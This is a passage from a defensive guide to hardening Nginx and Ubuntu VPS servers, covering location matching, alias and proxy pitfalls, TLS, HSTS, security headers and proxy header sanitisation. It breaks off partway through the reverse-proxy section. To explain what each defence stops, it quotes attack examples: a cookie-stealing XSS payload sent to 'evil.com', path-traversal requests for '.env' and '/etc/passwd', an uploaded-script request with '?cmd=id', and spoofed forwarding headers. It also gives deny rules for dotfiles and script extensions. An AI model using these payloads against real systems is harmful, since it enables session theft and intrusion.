# Mastering Nginx & Linux VPS Security: From Beginner to Production-Grade

A comprehensive, framework-agnostic engineering reference for securing **Nginx** and **Ubuntu/Linux VPS infrastructure** for any website, REST/GraphQL API, WebSocket service, or static application.

For every directive, header, and system control in this guide, you will find:
1. **What it is:** Exact syntax and valid configuration context (`main`, `http`, `server`, `location`, or OS config file).
2. **How it works internally:** What Nginx's event loop, worker processes, memory zones, or the Linux kernel do under the hood.
3. **Why it is needed:** The exact vulnerability, protocol flaw, or failure mode it mitigates, with a concrete attack scenario.
4. **Production config & gotchas:** Copy-pasteable configuration blocks and common misconfigurations to avoid.

---

## Table of Contents

- [Part 1: Nginx Architecture & Request Lifecycle](#part-1-nginx-architecture--request-lifecycle)
- [Part 2: Basic Nginx Hardening](#part-2-basic-nginx-hardening)
- [Part 3: HTTP Security Headers (Deep Dive)](#part-3-http-security-headers-deep-dive)
- [Part 4: Reverse Proxy, Upstream & WebSocket Security](#part-4-reverse-proxy-upstream--websocket-security)
- [Part 5: DDoS, Slowloris & Brute-Force Mitigation in Nginx](#part-5-ddos-slowloris--brute-force-mitigation-in-nginx)
- [Part 6: Ubuntu/Linux VPS Security (Full-Stack Infrastructure)](#part-6-ubuntulinux-vps-security-full-stack-infrastructure)
- [Part 7: CDN/WAF Integration & Real-IP Restoration](#part-7-cdnwaf-integration--real-ip-restoration)
- [Part 8: Auditing, Testing & Incident Response](#part-8-auditing-testing--incident-response)

---

## Part 1: Nginx Architecture & Request Lifecycle

Understanding Nginx's process model and configuration evaluation order is a prerequisite for writing secure configs. Most Nginx security bugs are not zero-days—they are misunderstandings of how Nginx parses blocks and inherits directives.

### 1.1 Master vs. Worker Processes & Event-Driven Non-Blocking I/O

#### `worker_processes` & `worker_connections`
- **What it is:**
  - `worker_processes auto;` — Context: `main` (top level of `/etc/nginx/nginx.conf`)
  - `worker_connections 1024;` — Context: `events` (inside `main` of `/etc/nginx/nginx.conf`)
- **How it works internally:**
  Nginx uses a **Master-Worker architecture**:
  1. **Master Process (runs as `root`):** Reads and validates `nginx.conf`, binds to privileged ports (`80`, `443`), opens log files, and spawns/manages worker processes. It never handles client traffic directly.
  2. **Worker Processes (run as unprivileged `www-data` or `nginx`):** Each worker is a **single-threaded, event-driven process** using OS-level multiplexing (`epoll` on Linux, `kqueue` on BSD). Instead of spawning one thread/process per TCP connection (which consumes megabytes of RAM per client and collapses under Slowloris attacks), a single worker maintains an event loop that monitors thousands of open sockets simultaneously. When a socket has readable bytes or is ready to write, `epoll` notifies the worker, which processes that non-blocking I/O chunk and immediately moves to the next socket.
  - Setting `worker_processes auto;` tells Nginx to spawn one worker per CPU core, maximizing CPU cache locality without context-switching overhead.
  - The theoretical maximum simultaneous connections is:
    `max_clients = worker_processes * worker_connections`
    *(Note: When acting as a reverse proxy, each client consumes **2** connections—one client-to-Nginx, one Nginx-to-upstream—so effective proxy capacity is halved.)*
- **Why it is needed:**
  If `worker_connections` is too low (e.g., `512` on a busy proxy), a small connection spike or slow-client attack exhausts all available connection slots, causing Nginx to drop new legitimate users with `worker_connections are not enough` in `error.log`. Conversely, setting `worker_connections` higher than the OS file-descriptor limit (`ulimit -n` / `worker_rlimit_nofile`) causes `Too many open files` errors under load.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/nginx.conf (main context)
  user www-data;
  worker_processes auto;
  worker_rlimit_nofile 65535; # Must be >= worker_connections * 2

  events {
      worker_connections 4096;
      multi_accept on;        # Accept all queued connections per epoll wakeup
      use epoll;              # Explicit on Linux (default)
  }
  ```
  - **Gotcha:** Never run workers as `root` (`user root;`). If an attacker exploits a vulnerability in a third-party Nginx module, they gain `root` shell access instead of being trapped as `www-data`.

---

### 1.2 Configuration Hierarchy (`nginx.conf` -> `http` -> `conf.d` -> `server` -> `location`)

- **What it is:**
  Nginx configuration is a tree of nested contexts:
  ```text
  /etc/nginx/nginx.conf
   ├── main context (user, worker_processes, pid, error_log)
   ├── events { ... }
   └── http { ... }                         <-- Global HTTP settings & shared memory zones
        ├── include /etc/nginx/conf.d/*.conf;
        └── include /etc/nginx/sites-enabled/*;
             └── server { ... }             <-- Virtual host (domain + port)
                  ├── location / { ... }    <-- URI path routing
                  └── location /api/ { ... }
  ```
- **How it works internally:**
  When Nginx starts or reloads (`nginx -s reload`), the master process parses `nginx.conf` top-to-bottom into an in-memory configuration tree. Directives in outer blocks are **inherited** by inner blocks *unless* overridden—with critical exceptions (like `add_header` and `proxy_set_header`, covered below).
  - `http` context directives allocate global shared memory zones (e.g., `limit_req_zone`, `limit_conn_zone`, `ssl_session_cache`) using `mmap` so all worker processes share counters and TLS session tickets.
  - `server` blocks select virtual hosts based on `listen` IP:port and the HTTP `Host` header (`server_name`).
  - `location` blocks match the normalized URI path after Nginx decodes percent-encoding (`%20`, etc.) and resolves `.` and `..` segments.
- **Why it is needed:**
  Placing a `limit_req_zone` inside `server` or `location` causes a syntax error (`"limit_req_zone" directive is not allowed here`), while placing a `server`-level `add_header` without understanding inheritance silently strips security headers from API routes.
- **Gotcha:** `sites-available/` vs `sites-enabled/` is a Debian/Ubuntu convention; `conf.d/*.conf` is loaded by default on all distributions. Ensure you don't accidentally leave backup files like `site.conf.bak` or `default` inside `sites-enabled/` or `conf.d/` if your `include` glob matches `*`.

---

### 1.3 `location` Matching Priority & Evaluation Order

- **What it is:**
  Syntax: `location [ = | ~ | ~* | ^~ ] uri { ... }` — Context: `server`, `location`.
- **How it works internally:**
  Nginx does **not** pick the first `location` block in the file for prefix matches, nor does it necessarily pick the longest regex. It follows a strict 4-step algorithm:
  1. **Exact match (`location = /path`):** Checked first. If matched, Nginx **stops immediately** and uses this block.
  2. **Longest prefix match (`location /prefix` or `location ^~ /prefix`):** Nginx checks all non-regex prefix locations and remembers the **longest** matching prefix.
     - If the longest matching prefix has the **`^~`** modifier (e.g., `location ^~ /static/`), Nginx **stops immediately** and skips all regex checks.
  3. **Regex match (`~` case-sensitive, `~*` case-insensitive):** Evaluated **in the exact order they appear in the config file**. The **first** regex that matches wins and overrides the plain prefix match from Step 2.
  4. **Fallback:** If no regex matches, Nginx uses the longest plain prefix match remembered from Step 2.
- **Why it is needed (Real-world attack scenario):**
  Suppose you have a rule blocking `.env` or `.php` files using a regex:
  `location ~ /\. { deny all; }`
  And you also have an upload directory or static path using `location ^~ /uploads/ { ... }`. Because `^~` halts regex evaluation, an attacker who uploads `shell.php` or `.htaccess` to `/uploads/` will **bypass** your regex security rules! Conversely, if you put `location ~* \.(jpg|png)$` *before* `location ~ /\.`, a request to `/.git/evil.jpg` matches the first regex and bypasses your dotfile blocker.
- **Production config & gotchas:**
  ```nginx
  # 1. Exact match for health check (fastest, stops immediately)
  location = /healthz {
      access_log off;
      return 200 "ok\n";
  }

  # 2. Security deny regexes MUST come BEFORE any other regex locations
  location ~ /\.(?!well-known) {
      deny all;
      return 404;
  }

  # 3. Prefix match (does NOT use ^~ if you want regex security rules to still apply)
  location /uploads/ {
      # ...
  }
  ```

---

### 1.4 Common Nginx Security Pitfalls

#### Pitfall A: `add_header` Inheritance Override
- **How it works internally:** In Nginx, array-like directives (`add_header`, `proxy_set_header`, `fastcgi_param`) are inherited from `http` -> `server` -> `location` **only if the inner block defines zero directives of that same type**. The moment you add a single `add_header` inside a `location` block (e.g., `add_header Cache-Control "no-store";`), **every `add_header` from the `server` block (HSTS, CSP, X-Frame-Options) is completely discarded** for that `location`.
- **Attack scenario:** You configure `Strict-Transport-Security` and `Content-Security-Policy` at the `server` level, then add `add_header Cache-Control "public, max-age=3600";` inside `location /assets/` or `add_header Access-Control-Allow-Origin ...;` inside `location /api/`. Suddenly, `/api/` responses have **zero security headers**, exposing API responses to clickjacking or MIME-sniffing.
- **Fix:** Either centralize all `add_header` directives in a snippet (`include /etc/nginx/snippets/security-headers.conf;`) and re-include it in every `location` that defines its own `add_header`, or use `ngx_headers_more` (`more_set_headers`).

#### Pitfall B: `if` Is Evil (Inside `location`)
- **How it works internally:** Nginx's `if` directive comes from the `rewrite` module, which executes at an earlier phase than `location` content handlers. Inside a `location` block, `if` actually creates an **implicit nested anonymous `location`** that does not inherit directives like `proxy_pass` or `try_files` cleanly, leading to bypassed auth, skipped `try_files`, or segfaults in older versions.
- **Safe uses of `if`:** Only `return ...;` or `rewrite ... last;` inside `if` are considered safe. For anything else (like header/bot/method filtering), use `map` in the `http` context or `limit_except` in `location`.

#### Pitfall C: `alias` Path Traversal
- **How it works internally:** Unlike `root` (which appends the URI to the path), `alias` replaces the matched `location` prefix.
- **Attack scenario:**
  ```nginx
  # VULNERABLE: Missing trailing slash on location!
  location /static {
      alias /var/www/app/static/;
  }
  ```
  An attacker requests `https://example.com/static../.env` or `/static../etc/passwd`. Nginx matches `/static`, replaces `/static` with `/var/www/app/static/`, and appends `../.env` -> `/var/www/app/static/../.env` -> `/var/www/app/.env`!
- **Fix:** Always ensure both `location` and `alias` end with a trailing slash (or neither does):
  ```nginx
  location /static/ {
      alias /var/www/app/static/;
  }
  ```

#### Pitfall D: `proxy_pass` Trailing-Slash Traps
- **How it works internally:**
  - `proxy_pass http://127.0.0.1:8080;` (no URI/slash): Passes the **exact original URI** to the backend (`/api/users` -> `http://127.0.0.1:8080/api/users`).
  - `proxy_pass http://127.0.0.1:8080/;` (trailing slash): Strips the `location` prefix and appends the remainder (`/api/users` -> `http://127.0.0.1:8080/users`).
- **Gotcha / Attack scenario:** Combining `proxy_pass` with a URI path can cause Nginx to **re-encode or normalize** the URI differently from the backend, leading to path-normalization mismatches (e.g., an Nginx `location /admin/` auth check bypassed via `/api/../admin/` if the backend normalizes `..` differently). Always keep URI normalization consistent and avoid rewriting paths unpredictably.

---

## Part 2: Basic Nginx Hardening

### 2.1 Hiding Server Identity (`server_tokens off`)
- **What it is:** `server_tokens off;` — Context: `http`, `server`, `location`.
- **How it works internally:** By default, Nginx embeds `Server: nginx/<version> (<OS>)` in HTTP response headers and injects the version string into default `403`/`404`/`502` HTML error pages. Setting `server_tokens off;` instructs the header filter and error-page generator to emit only `Server: nginx`.
- **Why it is needed:** Automated vulnerability scanners (Nuclei, Shodan, masscan) fingerprint exact software versions (e.g., `nginx/1.18.0 (Ubuntu)`) to match against CVE databases and launch targeted exploits immediately.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/conf.d/hardening.conf (http context)
  server_tokens off;
  ```
  - **Gotcha:** `server_tokens off;` does *not* remove the `Server: nginx` header completely (that requires compiling `headers-more-nginx-module`), nor does it hide backend headers like `X-Powered-By` (see `proxy_hide_header` in Part 4).

### 2.2 Disabling Unused HTTP Methods (`limit_except`)
- **What it is:** `limit_except <methods> { ... }` — Context: `location`.
- **How it works internally:** Executes during the access phase inside a `location` block. Any HTTP request whose method is *not* in the allowlist is subjected to the directives inside the `limit_except` block (typically `deny all;`, returning `403 Forbidden`, or `405` via `map`). Note that `GET` automatically includes `HEAD`.
- **Why it is needed:** Legacy or diagnostic HTTP methods (`TRACE`, `TRACK`, `CONNECT`, `PROPFIND`, `MKCOL`, `DEBUG`) can be abused for Cross-Site Tracing (XST) to steal `HttpOnly` cookies, open-proxy tunneling (`CONNECT`), or WebDAV reconnaissance.
- **Production config & gotchas:**
  ```nginx
  # Inside a static file location (only read methods allowed)
  location / {
      limit_except GET HEAD {
          deny all;
      }
  }

  # Inside an API proxy location (standard REST methods only)
  location /api/ {
      limit_except GET HEAD POST PUT PATCH DELETE OPTIONS {
          deny all;
      }
      proxy_pass http://127.0.0.1:8080;
  }
  ```
  - **Gotcha:** Using `limit_except` is much safer than `if ($request_method !~ ...)` inside `location`.

### 2.3 Disabling Directory Listing (`autoindex off`)
- **What it is:** `autoindex off;` — Context: `http`, `server`, `location`.
- **How it works internally:** When a request maps to a directory (e.g., `/assets/`) and no `index` file (`index.html`) exists, `ngx_http_autoindex_module` would otherwise read the directory entries (`readdir()`) and generate an HTML file listing. Setting `autoindex off;` (the default, but worth enforcing explicitly) returns `403 Forbidden` instead.
- **Why it is needed:** Attackers enumerate `/uploads/`, `/backups/`, or `/assets/` to discover unlinked files, user uploads, database dumps, or internal build artifacts.
- **Production config:**
  ```nginx
  # /etc/nginx/conf.d/hardening.conf (http context)
  autoindex off;
  ```

### 2.4 Blocking Dotfiles, Backup Files & Config Artifacts
- **What it is:** Regex `location` blocks with `deny all;` or `return 404;` — Context: `server`.
- **How it works internally:** Evaluated during the regex `location` matching phase. `deny all;` (from `ngx_http_access_module`) immediately terminates request processing with `403 Forbidden` before any file descriptor is opened on disk. Using `return 404;` is even stealthier because it denies attackers confirmation that the file exists.
- **Why it is needed (Real-world attack scenario):** Within minutes of a new IP or domain going live, bots scan `/.env`, `/.git/HEAD`, `/.git/config`, `/.svn/entries`, `/wp-config.php.bak`, `/backup.sql`, `/docker-compose.yml`, and `/application.log`. A single exposed `.env` or `.git` directory leaks database credentials, JWT signing secrets, and cloud API keys.
- **Production config & gotchas:**
  ```nginx
  # Block all dotfiles (.env, .git, .svn, .htaccess, .DS_Store)
  # Exception: allow /.well-known/ for ACME/Let's Encrypt TLS certificate challenges
  location ~ /\.(?!well-known) {
      deny all;
      access_log off;
      log_not_found off;
      return 404;
  }

  # Block backup, database dump, config, and log files
  location ~* \.(bak|conf|dist|fla|inc|ini|log|orig|psd|sh|sql|swp|swo|tar|gz|zip|yml|yaml|toml|lock)$ {
      deny all;
      access_log off;
      log_not_found off;
      return 404;
  }
  ```
  - **Gotcha:** Do **not** block `.well-known` if you use Certbot / Let's Encrypt HTTP-01 challenges (`/.well-known/acme-challenge/`), or certificate renewals will fail! The negative lookahead `(?!well-known)` handles this cleanly.

### 2.5 Preventing Script Execution (PHP/CGI) in Upload Directories
- **What it is:** Dedicated `location` block matching executable extensions inside writable/upload paths — Context: `server`.
- **How it works internally:** Even if your server runs PHP-FPM, CGI, or Python/Perl handlers elsewhere, matching `/uploads/` with a prefix or regex that either forces `return 403;` on script extensions or disables `fastcgi_pass` ensures Nginx never forwards uploaded files to an interpreter.
- **Why it is needed (Real-world attack scenario):** An attacker bypasses your application's file-upload validation (e.g., uploading `avatar.php` or `exploit.phtml` with a fake `image/jpeg` MIME type) and then requests `https://example.com/uploads/avatar.php?cmd=id`. If Nginx matches `location ~ \.php$` globally, it executes the uploaded file on your server (Remote Code Execution).
- **Production config:**
  ```nginx
  # Never execute scripts inside upload or media directories
  location ~* ^/(uploads|media|files)/.*\.(php|phtml|php3|php4|php5|php7|phps|cgi|pl|py|jsp|asp|aspx|sh|bash)$ {
      deny all;
      return 403;
  }
  ```

### 2.6 HTTPS Enforcement, HSTS & TLS 1.2/1.3 Hardening
- **What it is:**
  - HTTP-to-HTTPS redirect: `return 301 https://$host$request_uri;` — Context: `server` (port 80)
  - TLS directives (`ssl_protocols`, `ssl_ciphers`, `ssl_prefer_server_ciphers`, `ssl_session_cache`, `ssl_session_tickets`, `ssl_stapling`) — Context: `http` or `server`
  - HSTS header: `add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;` — Context: `server` (port 443)
- **How it works internally:**
  - **TLS Handshake:** Before any HTTP bytes are exchanged, OpenSSL (linked into Nginx) negotiates the TLS version and cipher suite. Restricting `ssl_protocols` to `TLSv1.2 TLSv1.3` disables broken protocols (SSLv3, TLS 1.0, TLS 1.1) vulnerable to POODLE and BEAST.
  - **`ssl_ciphers` & `ssl_prefer_server_ciphers`:** For TLS 1.2, forces AEAD ciphers with Forward Secrecy (`ECDHE` + `AES-GCM` / `CHACHA20-POLY1305`). `ssl_prefer_server_ciphers off;` is recommended for TLS 1.3 / modern Mozilla Intermediate profiles so mobile clients without AES-NI hardware can pick `CHACHA20-POLY1305` for faster, battery-friendly encryption, while `on` is used if you want strict server-side cipher ordering.
  - **`ssl_session_cache shared:SSL:10m; ssl_session_timeout 1d;`:** Allocates a 10 MB shared memory zone (~40,000 sessions) across all workers so returning clients resume TLS with an abbreviated handshake (1-RTT instead of 2-RTT).
  - **`ssl_session_tickets off;`:** Session tickets allow stateless resumption using a key stored in Nginx's memory. By default, Nginx generates one ticket key at startup and **never rotates it** until restart. If an attacker compromises the server's memory months later, they can decrypt all past captured traffic—breaking **Perfect Forward Secrecy (PFS)**. Turning tickets `off` forces stateful `ssl_session_cache` resumption, preserving PFS.
  - **`ssl_stapling on; ssl_stapling_verify on;`:** Nginx periodically queries the Certificate Authority's OCSP responder, caches the signed revocation status, and "staples" it into the TLS handshake. Clients verify the cert isn't revoked without making a slow, privacy-leaking third-party OCSP request.
  - **HSTS (`Strict-Transport-Security`):** Tells the browser to **never** make a plain HTTP request to your domain for `max-age` seconds (31,536,000 = 1 year), converting `http://` links internally to `https://` before any packet leaves the device.
- **Why it is needed (Real-world attack scenario):** Without HSTS, a user on public café Wi-Fi typing `example.com` sends an initial unencrypted `GET http://example.com` request. An attacker running `sslstrip` intercepts that first packet, proxies HTTPS to your server, and serves plain HTTP to the victim—stealing session cookies and passwords without triggering a browser certificate warning.
- **Production config & gotchas:**
  ```nginx
  # 1. Force HTTP -> HTTPS (Port 80)
  server {
      listen 80;
      listen [::]:80;
      server_name example.com www.example.com;

      # Allow ACME renewal over HTTP if needed, redirect everything else
      location /.well-known/acme-challenge/ {
          root /var/www/certbot;
      }
      location / {
          return 301 https://example.com$request_uri;
      }
  }

  # 2. Hardened HTTPS Server (Port 443)
  server {
      listen 443 ssl;
      listen [::]:443 ssl;
      http2 on; # (Nginx 1.25.1+; use "listen 443 ssl http2;" on older versions)
      server_name example.com;

      ssl_certificate     /etc/letsencrypt/live/example.com/fullchain.pem;
      ssl_certificate_key /etc/letsencrypt/live/example.com/privkey.pem;

      # TLS 1.2 & 1.3 only
      ssl_protocols TLSv1.2 TLSv1.3;
      ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305;
      ssl_prefer_server_ciphers off;

      # Session caching & Forward Secrecy
      ssl_session_cache shared:SSL:10m;
      ssl_session_timeout 1d;
      ssl_session_tickets off;

      # OCSP Stapling
      ssl_stapling on;
      ssl_stapling_verify on;
      ssl_trusted_certificate /etc/letsencrypt/live/example.com/chain.pem;
      resolver 1.1.1.1 8.8.8.8 valid=300s;
      resolver_timeout 5s;

      # HSTS (only enable "preload" once you are 100% sure all subdomains support HTTPS)
      add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
  }
  ```
  - **Gotcha:** Never send `Strict-Transport-Security` over plain HTTP (port 80)—browsers ignore it per RFC 6797, and it wastes bytes. Also, do **not** add `includeSubDomains` or `preload` if you have *any* subdomain (e.g., `staging.example.com`) that lacks valid HTTPS, or browsers will permanently lock users out of it.

---

## Part 3: HTTP Security Headers (Deep Dive)

HTTP security headers instruct the user's browser on how to isolate, render, and restrict your site's content. In Nginx, they are configured using `add_header <Name> "<Value>" always;` in the `http`, `server`, or `location` context.

### 3.1 Why the `always` Flag Is Critical on `add_header`
- **What it is:** The `always` keyword at the end of `add_header Name "Value" always;` — Context: `http`, `server`, `location`.
- **How it works internally:** By default (without `always`), Nginx's `ngx_http_headers_filter_module` **only** attaches `add_header` headers to responses with status codes `200`, `201`, `204`, `206`, `301`, `302`, `303`, `304`, `307`, and `308`. It **silently omits** them on all `4xx` (`400`, `401`, `403`, `404`, `429`) and `5xx` (`500`, `502`, `503`) responses!
- **Why it is needed (Real-world attack scenario):** Suppose your API returns a `401 Unauthorized` or `404 Not Found` HTML/JSON body that reflects user input, or your `404` page is framed by an attacker (`<iframe>`) to trick users into clicking something. Without `always`, `X-Frame-Options`, `Content-Security-Policy`, `X-Content-Type-Options`, and `Strict-Transport-Security` are **missing** on every error response.
- **Gotcha:** Always append `always` to every security `add_header` directive.

---

### 3.2 `Content-Security-Policy` (CSP)
- **What it is:**
  `add_header Content-Security-Policy "<policy-directives>" always;` — Context: `http`, `server`, `location`.
- **How it works internally:** When the browser parses the HTML response, its security engine builds an allowlist of origins and execution rules per resource type (`script-src`, `style-src`, `img-src`, `connect-src`, `font-src`, `object-src`, `base-uri`, `form-action`, `frame-ancestors`). Any script, stylesheet, `fetch()`/`XHR` call, or WebSocket connection violating the policy is **blocked before execution/transmission**, and optionally reported to a `report-uri` / `report-to` endpoint.
- **Key Mechanisms (`nonce` & `strict-dynamic`):**
  - **Why `'unsafe-inline'` and domain allowlists fail:** Allowing `'unsafe-inline'` lets injected `<script>alert(1)</script>` execute, defeating XSS protection. Allowing broad CDNs (`https://cdn.example.com`) can often be bypassed via JSONP endpoints or open redirects hosted on that CDN.
  - **`nonce-<random>`:** Your backend (or Nginx `sub_filter` + `$request_id`) generates a fresh, cryptographically random base64 token per HTTP request and injects it into both the CSP header (`'nonce-r4nd0m'`) and legitimate `<script nonce="r4nd0m">` tags. An attacker injecting `<script>` cannot guess the per-request nonce, so the browser refuses to execute the injected script.
  - **`'strict-dynamic'`:** Tells modern browsers: *"Trust scripts loaded by an already-trusted (nonced) script, and ignore legacy host allowlists."* This allows legitimate bundle loaders to dynamically load chunks without whitelisting dozens of domains.
- **Why it is needed (Real-world attack scenario):** An attacker finds a Stored XSS vulnerability in a user profile bio or comment field (`<script>fetch('https://evil.com/steal?c='+document.cookie)</script>`). Even though the XSS payload is in the HTML, a strict CSP blocks both the inline script execution (`script-src 'nonce-...'`) and the data exfiltration (`connect-src 'self'`).
- **Production config & gotchas:**
  ```nginx
  # Strict CSP for a web application using per-request Nginx $request_id as a nonce
  # (Or generate the nonce in your backend application and pass it via upstream headers)
  add_header Content-Security-Policy "default-src 'self'; script-src 'self' 'nonce-$request_id' 'strict-dynamic'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self' data:; connect-src 'self' wss://example.com; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; upgrade-insecure-requests;" always;

  # Strict CSP for pure JSON/API endpoints (no HTML/scripts should ever execute here)
  location /api/ {
      add_header Content-Security-Policy "default-src 'none'; frame-ancestors 'none';" always;
      # Remember: re-include all other security headers here because add_header overrides parent!
      include /etc/nginx/snippets/security-headers-common.conf;
      proxy_pass http://127.0.0.1:8080;
  }
  ```
  - **Gotcha:** Start with `Content-Security-Policy-Report-Only` in staging/production before enforcing, so you don't accidentally break payment widgets, analytics, or OAuth popups. Also note that `$request_id` in Nginx is 32 hex chars (128-bit random) per request—convenient if your HTML is static and you inject it via `sub_filter`, though backend-generated cryptographic nonces are preferred for dynamic SSR apps.

---

### 3.3 `X-Frame-Options` & CSP `frame-ancestors` (Clickjacking)
- **What it is:**
  - `add_header X-Frame-Options "DENY" always;` (or `"SAMEORIGIN"`)
  - CSP directive: `frame-ancestors 'none';` (or `'self' https://trusted.com`)
- **How it works internally:** Instructs the browser's rendering engine whether the current document may be embedded inside `<frame>`, `<iframe>`, `<embed>`, or `<object>`. `X-Frame-Options` is the legacy header (supports only `DENY` or `SAMEORIGIN`); `frame-ancestors` in CSP Level 2+ supersedes it and supports multiple explicit origins.
- **Why it is needed (Real-world attack scenario):** **Clickjacking (UI Redressing).** An attacker creates `https://free-prizes.evil` with an invisible (`opacity: 0`) `<iframe>` pointing to `https://example.com/settings/delete-account` positioned directly over a visible `"Claim Prize!"` button. The logged-in victim clicks `"Claim Prize!"` and unknowingly clicks `"Confirm Delete Account"` on your site.
- **Production config & gotchas:**
  ```nginx
  add_header X-Frame-Options "DENY" always;
  # Pair with frame-ancestors 'none' inside Content-Security-Policy
  ```
  - **Gotcha:** Setting both `X-Frame-Options: DENY` and `frame-ancestors 'none'` provides defense-in-depth for both legacy and modern browsers. If you *do* need same-origin framing, use `SAMEORIGIN` and `frame-ancestors 'self'`.

---

### 3.4 `X-Content-Type-Options: nosniff` (MIME Sniffing)
- **What it is:** `add_header X-Content-Type-Options "nosniff" always;` — Context: `http`, `server`, `location`.
- **How it works internally:** Disables the browser's MIME-type sniffing heuristic. Browsers normally inspect the first few bytes of a response if the `Content-Type` header is ambiguous or missing—for example, treating a `.txt` or `.jpg` file containing `<script>` tags as `text/html`. With `nosniff`, the browser strictly obeys the `Content-Type` sent by Nginx and refuses to execute scripts/stylesheets whose MIME type doesn't match (`text/javascript`, `text/css`).
- **Why it is needed (Real-world attack scenario):** A user uploads a malicious file named `avatar.png` whose contents are actually `<html><script>...</script></html>`. If served as `text/plain` or `application/octet-stream` without `nosniff`, older or permissive browsers sniff the HTML tags and execute the XSS payload in your origin's security context.
- **Production config:**
  ```nginx
  add_header X-Content-Type-Options "nosniff" always;
  ```

---

### 3.5 `Referrer-Policy` & `Permissions-Policy`
- **What it is:**
  - `add_header Referrer-Policy "strict-origin-when-cross-origin" always;`
  - `add_header Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=(), usb=()" always;`
- **How it works internally:**
  - **`Referrer-Policy`:** Controls how much of the current URL is sent in the `Referer` HTTP header when a user clicks an outbound link or loads an external image/script. `strict-origin-when-cross-origin` sends the full path on same-origin requests, only the scheme+domain (`https://example.com/`) on cross-origin HTTPS requests, and **nothing** when downgrading to HTTP.
  - **`Permissions-Policy`:** Replaces the older `Feature-Policy` header. It disables powerful browser hardware/sensor APIs (`camera`, `microphone`, `geolocation`, `usb`, `fullscreen`) for your document and any embedded third-party `<iframe>`s unless explicitly permitted.
- **Why it is needed (Real-world attack scenario):**
  - Without `Referrer-Policy`, if a user visits `https://example.com/reset-password?token=secret123` and clicks an external link or loads a third-party analytics pixel, the secret reset token leaks in the `Referer` header to that third party's server logs.
  - Without `Permissions-Policy`, a compromised third-party ad/widget `<iframe>` or XSS payload can silently prompt for or access the user's microphone, camera, or precise GPS location.
- **Production config:**
  ```nginx
  add_header Referrer-Policy "strict-origin-when-cross-origin" always;
  add_header Permissions-Policy "geolocation=(), microphone=(), camera=(), payment=(), usb=(), magnetometer=(), gyroscope=()" always;
  ```

---

### 3.6 Cross-Origin Isolation Headers: `COOP`, `COEP`, and `CORP`
- **What it is:**
  - `add_header Cross-Origin-Opener-Policy "same-origin" always;` (COOP)
  - `add_header Cross-Origin-Embedder-Policy "require-corp" always;` (COEP)
  - `add_header Cross-Origin-Resource-Policy "same-origin" always;` (CORP)
- **How it works internally:**
  - **COOP (`same-origin`):** Ensures that if an attacker's tab opens your site via `window.open()`, your page is placed in a **separate browsing context group** (separate OS process in Chromium/Firefox). `window.opener` is severed (`null`).
  - **COEP (`require-corp`):** Prevents your page from loading any cross-origin subresource (images, scripts, fonts) unless that remote server explicitly opts in via `Cross-Origin-Resource-Policy: cross-origin` or CORS (`Access-Control-Allow-Origin`).
  - **CORP (`same-origin` or `same-site`):** Tells browsers not to allow other websites to embed your images, scripts, or API responses in `<img>`, `<script>`, or `fetch()` no-cors requests.
- **Why it is needed (Real-world attack scenario):**
  - **Spectre / Side-Channel Attacks:** Without COOP+COEP, an attacker page can open your app in a popup or iframe inside the same renderer process and use high-resolution timers (`SharedArrayBuffer` / `performance.now()`) to read cross-origin secrets from shared CPU cache memory.
  - **XS-Leaks / Cross-Site Script Inclusion (XSSI):** Without CORP, an attacker site can embed `<script src="https://example.com/api/user-status">` or `<img src="https://example.com/private/chart.png">` and infer private user state from load timings, errors, or image dimensions.
- **Production config & gotchas:**
  ```nginx
  # Safe baseline for almost all apps (breaks nothing, stops XS-Leaks & window.opener abuse)
  add_header Cross-Origin-Opener-Policy "same-origin" always;
  add_header Cross-Origin-Resource-Policy "same-origin" always;

  # Enable COEP only if all third-party assets (CDNs, fonts, avatars) send CORP/CORS headers
  # add_header Cross-Origin-Embedder-Policy "require-corp" always;
  ```
  - **Gotcha:** Enabling `COEP: require-corp` *will* block third-party images (like Gravatar, Google avatars, or external CDNs) if those external servers don't return `Cross-Origin-Resource-Policy: cross-origin`. Test thoroughly before enabling COEP, whereas `COOP: same-origin` (or `same-origin-allow-popups` if you use OAuth popups like Google/GitHub login) and `CORP: same-origin` are safe for most sites.

---

## Part 4: Reverse Proxy, Upstream & WebSocket Security

When Nginx sits in front of an application server (Go, Python, Node.js, Java, Rust, etc.) listening on `127.0.0.1:8080`, Nginx acts as the **security boundary**. Everything crossing into the backend must be sanitized.

### 4.1 Stripping & Overwriting Untrusted Client Headers
- **What it is:** `proxy_set_header <Header> <Value>;` — Context: `http`, `server`, `location`.
- **How it works internally:** By default, `ngx_http_proxy_module` forwards almost all incoming client HTTP headers verbatim to the upstream backend. If a client sends `X-Forwarded-For: 127.0.0.1` or `X-Real-IP: 10.0.0.1`, Nginx passes that spoofed header straight through unless you explicitly overwrite it using Nginx's trusted connection variables (`$remote_addr`, `$proxy_add_x_forwarded_for`, `$scheme`).
- **Why it is needed (Real-world attack scenario):**
  - **Rate-Limit & IP-Allowlist Bypass:** An attacker sends `X-Forwarded-For: 127.0.0.1` in their HTTP request. If your backend reads `X-Forwarded-For` to identify the client IP, the attacker bypasses IP-based rate limits, fraud detection, or admin IP allowlists!
  - **HTTPS Downgrade / Redirect Loops:** If a client sends `X-Forwarded-Proto: http` over an HTTPS connection and Nginx doesn't overwrite it with `$scheme`, the backend thinks the connection is insecure and either refuses to set `Secure` cookies or enters an infinite `301` redirect loop.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/snippets/proxy-params.conf
  proxy_http_version 1.1;

  # Overwrite untrusted client-supplied forwarding headers
  proxy_set_header Host              $host;
  proxy_set_header X-Real-IP         $remote_addr;
  proxy_set_header X-Forwarded-For   $remote_addr; # Use $remote_addr (NOT $proxy_add_x_forwarded_for) when Nginx is the edge proxy!
  proxy_set_header X-Forwarded-Proto $scheme;
  proxy_set_header X-Forwarded-Host  $host;
  proxy_set_header X-Forwarded-Port  $server_port;

  # Strip internal/hop-by-hop headers an attacker might spoof
